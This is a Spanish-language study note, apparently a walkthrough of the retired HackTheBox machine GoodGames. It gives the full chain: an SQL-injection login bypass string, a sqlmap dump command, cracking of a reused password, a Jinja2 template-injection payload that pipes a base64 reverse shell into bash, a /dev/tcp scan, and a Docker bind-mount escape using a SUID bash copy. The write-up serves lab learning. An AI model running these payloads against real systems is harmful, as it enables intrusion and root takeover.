---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/GoodGames"
formato: máquina
leido: 
aliases:
  - HTB GoodGames
  - GoodGames
tags:
  - dominio/web
  - plataforma/linux
---

# @htb-goodgames

## De qué va

Máquina **GoodGames** de HackTheBox (Linux, Fácil, retirada). Cadena **web → root**: un **SQLi** de bypass de login, un **hash débil** crackeable de tabla, **reúso de contraseña** hacia un panel Flask con **SSTI (Jinja2)** para RCE, y un **escape de Docker** por un montaje `rw` del host.

## Cadena en una línea

`nmap` (sólo 80, Python 3.9.2) → login con **SQLi** `admin' or 1=1 -- -` (bypass; la validación de email es sólo de front) → `sqlmap` vuelca `main.user` → hash débil crackeado en CrackStation (`superadministrator`) → subdominio `internal-administration.goodgames.htb` (Flask) → **reúso de pass** → **SSTI** en *settings* (`{{7*7}}`→49) → RCE con `config.__class__.__init__.__globals__['os'].popen(...)` → shell en **contenedor** → `/home/augustus` montado `rw` del host → `ssh augustus@172.19.0.1` (reúso) → copio `bash` al mount, le pongo **SUID desde el contenedor (root)**, se refleja en el host → `bash -p` → root.

## Foothold — SQLi, crack y SSTI

> **Técnica:** [[MOC - SQL injection]] · [[SQLi contextos - matriz de referencia]] · [[Cracking offline - matriz de referencia]] · [[Reutilización de contraseñas]] · [[SSTI - ejecución directa]] · [[SSTI payloads - matriz de referencia]]
>
> 1. El login valida que el campo "parezca email" **antes** de la query, pero no sanea. Intercepto en Burp con un email válido y lo cambio a `admin' or 1=1 -- -` → entro como `admin`. **Validar ≠ sanitizar.**
> 2. `sqlmap -r goodgames.req -D main -T user --dump` saca el hash del admin; es un hash **sin sal, algoritmo débil** → CrackStation lo rompe a `superadministrator`.
> 3. El panel admin enlaza `internal-administration.goodgames.htb` (**Flask → Jinja2**). La misma pass **reusada** entra.
> 4. En *settings*, el campo `name` evalúa `{{7*7}}` → **49**: SSTI confirmada. RCE por la cadena Jinja2 estándar, con reverse shell en base64 y `${IFS}` como separador:
>    ```jinja
>    {{config.__class__.__init__.__globals__['os'].popen('echo${IFS}<b64>${IFS}|base64${IFS}-d|bash').read()}}
>    ```
> 5. **Confirma:** shell dentro del contenedor; `user.txt`.

^foothold

## Root — escape de Docker por montaje del host

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] · [[Escape de contenedor por montaje del host]] · [[Reutilización de contraseñas]]
>
> 1. Señales de contenedor (`/.dockerenv`, hostname hex). `/home/augustus` muestra **UID 1000 sin nombre** → viene de afuera; `mount` confirma que está **montado `rw` desde el host**.
> 2. Escaneo del host (`172.19.0.1`, gateway por convención de Docker) con Bash puro (`/dev/tcp`) → **22 abierto**. `ssh augustus@172.19.0.1` con la pass reusada entra al **host**.
> 3. El escape: `/home/augustus` es el **mismo inode** en host y contenedor. Como `augustus` en el host copio `bash` al dir montado; como **root en el contenedor** le pongo dueño root + SUID; el cambio se refleja en el host.
>    ```bash
>    # host (augustus):  cp /bin/bash .
>    # contenedor (root): chown root:root bash ; chmod 4755 bash
>    # host (augustus):  ./bash -p
>    ```
> 4. **Confirma:** `euid=0`; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[MOC - SQL injection]] · [[SSTI - ejecución directa]] · [[Reutilización de contraseñas]] · [[Enumeración de privesc Linux - matriz de referencia]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-goodgames`)
- [ ] Candidato a zettel: **escape de contenedor por bind mount `rw` del host** — ser root en el contenedor + mount compartido = `chown`/SUID que se reflejan en el host por el inode común.
- [ ] Candidato a fila de matriz: **validación de formato que no sanea** (bypass interceptando el request post-validación) como nota recurrente de login bypass.

## Notas

Tres reúsos de la misma pass en una máquina (admin web, panel Flask, `augustus` del host). El escape es el patrón más transferible: **root dentro de un contenedor con un bind mount `rw` del host es root sobre esos archivos del host** — el `chmod u+s` cruza la frontera porque el inode es el mismo. Cuando faltan herramientas en el contenedor, **Bash puro con `/dev/tcp`** alcanza para escanear el gateway.
